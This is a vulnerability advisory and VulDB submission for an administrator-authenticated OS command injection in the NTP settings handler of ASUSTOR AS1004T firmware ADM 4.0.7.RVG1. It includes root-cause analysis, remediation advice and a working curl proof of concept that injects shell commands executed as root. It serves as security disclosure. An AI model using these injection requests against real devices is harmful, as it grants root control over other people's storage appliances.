# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 NTP Server OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The time settings handler /portal/apis/settings/regional.cgi takes the "Server" parameter in its act=set&tab=Time action and builds the shell command "/usr/sbin/ntpdate -u <server>" with snprintf into a 256-byte stack buffer, then runs it through As_System() without quoting or filtering the value, so shell metacharacters supplied by the caller are executed by the CGI process, which runs as root. Reproduction: log in as administrator, then request /portal/apis/settings/regional.cgi?sid=<sid>&act=set&tab=Time&IsEnabled=Yes&Interval=daily&Server=127.0.0.1%3B%2Fbin%2Fbusybox%20touch%20%2Ftmp%2Fab_pwn%3B; the response reports {"success": false, "error_code": 5010, "error_msg": "/usr/sbin/ntpdate -u fail (-127)"} exactly as for the benign value 127.0.0.1, but the file /tmp/ab_pwn has been created as root. The action requires an administrator session (a non-administrator session is rejected with error_code 5000), and the administrator obtains root command execution on the NAS. Proposed CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (7.2).
```

---

## Technical Disclosure

### Summary

`regional.cgi` implements the ADM regional and time settings. Its `act=set&tab=Time` action
takes the NTP server name from the request and formats it into the shell command
`/usr/sbin/ntpdate -u <server>` without quoting. `As_System()` runs that string through the
shell, so a semicolon in the `Server` value terminates the `ntpdate` argument and executes the
rest as root.

### Affected Product and Firmware

| Item | Value |
| --- | --- |
| Vendor | ASUSTOR |
| Product | AS1004T |
| Firmware | ADM 4.0.7.RVG1 |
| Component | `/portal/apis/settings/regional.cgi` |
| Function | `Ntp_Client_Interval_Update` / `Ntp_Client_Server_Set` path, `As_System` |
| Privilege | CGI runs as root |

### Vulnerability Details and Root Cause

The `Server` request parameter is read with `Get_Param("Server")` after an administrator session
check (`Revive_Session(1)`; a non-administrator session is rejected with `error_code` 5000). The
value is interpolated into

```
/usr/sbin/ntpdate -u %s
```

(`.rodata` at `0x15514`) with `snprintf` into a 256-byte stack buffer and executed through
`As_System`, the ADM wrapper around `system()`. No shell metacharacter is rejected or escaped.
`As_System` call sites in `regional.cgi` are `0x12878` and `0x128d8`.

The request also requires the companion `IsEnabled` and `Interval` parameters, which are
ordinary settings fields and are satisfied by any valid value.

### Vulnerable Component / Function / Call Chain

```
GET /portal/apis/settings/regional.cgi?act=set&tab=Time&Server=<v>
  session check (admin)
  Get_Param("Server")                     -> v
  snprintf(buf, "/usr/sbin/ntpdate -u %s", v)
  As_System(buf)                          -> system() as root
     -> /bin/sh -c "/usr/sbin/ntpdate -u 127.0.0.1;/bin/busybox touch /tmp/ab_pwn;"
```

### Proof of Concept and Reproduction

`poc.sh` performs the two steps (login and injection) and can be run as
`./poc.sh <host:port> <admin-password>`:

```
# 1. administrator session
curl 'http://<host>:8000/portal/apis/login.cgi?act=login&account=admin&password=<pw>'
#    -> {"success": true, ..., "sid": "<sid>", ...}

# 2. benign control
curl 'http://<host>:8000/portal/apis/settings/regional.cgi?sid=<sid>&act=set&tab=Time&IsEnabled=Yes&Interval=daily&Server=127.0.0.1'
#    -> {"success": false, "error_code": 5010, "error_msg": "/usr/sbin/ntpdate -u fail (-1)"}

# 3. injection
curl 'http://<host>:8000/portal/apis/settings/regional.cgi?sid=<sid>&act=set&tab=Time&IsEnabled=Yes&Interval=daily&Server=127.0.0.1%3B%2Fbin%2Fbusybox%20touch%20%2Ftmp%2Fab_pwn%3B'
#    -> {"success": false, "error_code": 5010, "error_msg": "/usr/sbin/ntpdate -u fail (-127)"}
#    -> /tmp/ab_pwn created, owner root
```

### Observed Results and Evidence

Counterfactual ladder executed against a rehosted rootfs of the same firmware image with a
valid administrator session:

| Group | Input | Response | Side effect |
| --- | --- | --- | --- |
| A | `Server=127.0.0.1` | `{"success": false, "error_code": 5010, "error_msg": "/usr/sbin/ntpdate -u fail (-1)"}` | none |
| B | `Server=127.0.0.1;/bin/busybox touch /tmp/ab_pwn;` | `{"success": false, "error_code": 5010, "error_msg": "/usr/sbin/ntpdate -u fail (-127)"}` | `/tmp/ab_pwn` created as root |

The identical error envelope for the benign and the injected request shows that the response
body is not a reliable indicator; the proof is the file created by the injected command.

A non-administrator session against the same action returns
`{"success": false, "error_code": 5000}` and executes nothing, confirming that the vulnerable
action is administrator-only.

### Security Impact

Any caller who can obtain an administrator session executes arbitrary commands as root on the
NAS. That includes
persistence outside the ADM configuration, access to every stored volume and to the
administrator password database, and modification of the appliance's own update material.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS 3.1: `AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` = **7.2**

### Related CVEs / Novelty Analysis

- Six other issues are known for this platform (CIFS drive command injection, firewall rule
  handling, snapshot, music service, predictable session identifier and rsync client command
  injection). None of them is this NTP/time settings handler.
- A state-dependent lead is retained internally: the same server string is persisted to the
  root crontab (`30 12 * * * /bin/sh /usr/builtin/sbin/ntpupdate.sh <server>`) when a sync
  succeeds, which would be a separate scheduled-execution issue.

### Suggested Remediation

Do not build a shell command from the setting. Execute `ntpdate` through `execve` with an
argument vector (`/usr/sbin/ntpdate`, `-u`, server, `NULL`) and validate the server value as a
hostname or address before use. Apply the same rule to the crontab writer, which currently
embeds the value in a `sh` line.

### Disclosure Status

- Reported to the vendor: yes.
- Public advisory: pending; the `[CVE-TBD]` placeholder is intentional.
- CVE: requested through the team submission process.
